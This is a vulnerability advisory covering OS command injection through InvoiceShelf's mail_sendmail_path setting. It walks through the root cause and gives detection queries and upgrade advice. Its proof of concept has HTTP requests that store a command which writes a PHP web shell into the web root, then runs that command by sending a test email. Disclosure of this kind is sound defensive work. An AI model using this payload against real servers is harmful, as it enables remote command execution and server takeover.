---
title: "CVE-XXXX-XXXXXX - OS Command Injection via mail_sendmail_path in InvoiceShelf before 2.4.4"
date: 2026-09-24 03:57:00 +0800
categories: [Advisory, InvoiceShelf]
tags: [cve, command-injection, invoiceshelf]
media_subpath: /assets/img/posts/invoiceshelf-sendmail-path-rce
description: An InvoiceShelf company admin can store a shell command as the sendmail path, and it runs as the web server user every time the application sends an email.
---

InvoiceShelf's mail settings have a sendmail option with a free-text box for the sendmail path. A
path that becomes a command is always worth a look. This one goes to a shell with nothing in
between, and it runs again on every email the app sends.

- **Title**: OS command injection via `mail_sendmail_path`
- **Product**: InvoiceShelf
- **Affected Version**: 2.4.3 and earlier; 3.0.0-alpha.1 to 3.0.0-alpha.3
- **Fixed Version**: 2.4.4; 3.0.0-alpha.4
- **CVE ID**: CVE-XXXX-XXXXXX (not assigned yet)
- **Advisory**: [GHSA-gx2q-g65f-v6c6](https://github.com/InvoiceShelf/InvoiceShelf/security/advisories/GHSA-gx2q-g65f-v6c6)
- **CVSS 4.0**: 8.6 High, `CVSS:4.0/AV:N/AC:L/AT:N/PR:H/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N` (GHSA)
- **Author**: AdninAli (MDnyn)

## Vendor/Product Description

InvoiceShelf is a self-hosted invoicing app for freelancers and small businesses. It is built on
Laravel.

Source: <https://github.com/InvoiceShelf/InvoiceShelf>

## Vulnerability Overview

An administrator can pick `sendmail` as the mail driver and type the sendmail command's path. The
value is only checked to be a string. It is saved, loaded into Laravel's mail config on every boot,
and started through a shell when an email goes out. Anything after a `;` runs as its own command.

You need the `manage email config` ability, which a company administrator has. The command runs as
the web server user whenever the app sends an email: the test-mail button, an invoice, an estimate,
a payment receipt, a password reset. It stays stored, so it keeps running until someone changes the
setting.

Fixed in InvoiceShelf 2.4.4 and 3.0.0-alpha.4.

## Technical Details

### How I got there

I opened Settings, then Mail, and switched the driver to sendmail. A text box for the sendmail path
appeared, filled with `/usr/sbin/sendmail -bs -i`. That's a command, not a path. So the first
question was what the server checks before saving it.

The answer was in `MailEnvironmentRequest.php`: `nullable` and `string`. Nothing else.

Then I needed to know how Laravel actually runs it. I searched "laravel sendmail path how is it
executed" and ended up in Symfony Mailer, which Laravel uses underneath. Its
[`SendmailTransport`](https://github.com/symfony/mailer/blob/7.3/Transport/SendmailTransport.php)
starts the command with `proc_open()`. Whether that is dangerous depends on how it is called, so I
checked the [PHP manual for proc_open](https://www.php.net/manual/en/function.proc-open.php). An array
of arguments runs the program directly. A plain string goes through the shell. Symfony passes a
string.

So `;` should work. I went to the lab (the official Docker image, 2.3.3) and tried `; id` after the
real path. Whatever it printed went into the mailer's pipe, not back to me. The test-mail request
just failed with a `500`.

I needed the output somewhere I could read it. The web root is served, so the second command writes
a small PHP file into `public/`. I ended the value with `#`, so anything added after it becomes a
comment. That one worked.

### The bug

The request validation for the sendmail driver accepts any string:

`app/Http/Requests/MailEnvironmentRequest.php#L143-L146`

```php
case 'sendmail':
    return [
        'mail_sendmail_path' => [
            'nullable',
            'string',          // [1]
        ],
        // ...
    ];
```

At boot, the stored value becomes the sendmail command:

`app/Providers/AppConfigProvider.php#L97`

```php
case 'sendmail':
    Config::set('mail.mailers.sendmail.path',
        $mailSettings['mail_sendmail_path'] ?? '/usr/sbin/sendmail -bs -i'   // [2]
    );
```

[1] is the only check. [2] puts the value straight into the mailer config. Symfony's
`SendmailTransport` hands that string to `proc_open()`, PHP runs it with `/bin/sh -c`, and `;`, `&&`,
`|` and `$()` all work.

## Proof of Concept

As a company administrator, I saved a sendmail path with a second command after `;`. This one writes a
small PHP file into the public web root:

```http
POST /api/v1/mail/config HTTP/1.1
Host: <target>
Cookie: <administrator session>
X-XSRF-TOKEN: <token>
company: 1
Content-Type: application/json

{
  "mail_driver": "sendmail",
  "mail_sendmail_path": "/usr/sbin/sendmail -bs -i; echo '<?php system($_GET[\"cmd\"]); ?>' > /var/www/html/public/rce.php #",
  "from_name": "InvoiceShelf",
  "from_mail": "noreply@test.local"
}
```

![The stored mail configuration with the injected command, and the success response](01-stored-payload.png){: width="2840" height="470" }
_Figure 1: The application saves the sendmail path with the injected command_

Then I sent a test email. The mail transport starts the stored command. The response is a `500`
because the "sendmail" process closed early, and its message quotes the exact command that ran:

```http
POST /api/v1/mail/test HTTP/1.1
Host: <target>
Cookie: <administrator session>
X-XSRF-TOKEN: <token>
company: 1
Content-Type: application/json

{"to":"t@t.local","subject":"test","message":"test"}
```

![The test-mail request and the 500 error naming the command that ran](02-test-mail-trigger.png){: width="2846" height="362" }
_Figure 2: Sending a test email runs the stored command_

The planted file now runs commands as the web server user:

![rce.php?cmd=id returning uid=82(www-data)](03-uid-www-data.png){: width="1771" height="256" }
_Figure 3: The command output, uid=82(www-data)_

![InvoiceShelf Settings, Update App, showing current version 2.3.3](04-version.png){: width="2880" height="1180" }
_Figure 4: The affected version as installed_

## Detection

The command stays in the settings table until someone changes it. A legitimate sendmail path is a
binary with a few flags. Any `;`, `&&`, `|`, `$(` or backtick in it means the field was abused:

```sql
SELECT * FROM settings WHERE option = 'mail_sendmail_path';
```

Also check the web root for PHP files the application did not ship.

## Mitigation

Upgrade to InvoiceShelf 2.4.4, or 3.0.0-alpha.4 on the 3.x line.

On an older version, use the SMTP driver instead of sendmail, and check the stored sendmail path
with the query above.

## Final Notes

This was one of the quicker ones: a field that holds a command, a validator that only checks the
type, and a library that runs strings through a shell. Next time I see a "path" setting in an app,
I'll check whether it ends up in a shell before anything else. Thanks to Darko Gjorgjijoski for
coordinating the advisory. There is no CVE id yet; the title changes when one is assigned.

## Vendor Contact Timeline

- 2026-06-11: Confirmed in a local lab
- 2026-06-12: Reported to the maintainers through a GitHub private advisory
- 2026-09-23: GHSA-gx2q-g65f-v6c6 published; fixed in 2.4.4 and 3.0.0-alpha.4
- CVE: not assigned yet

## References

- <https://github.com/InvoiceShelf/InvoiceShelf/security/advisories/GHSA-gx2q-g65f-v6c6>
- <https://github.com/InvoiceShelf/InvoiceShelf>
- <https://www.php.net/manual/en/function.proc-open.php>
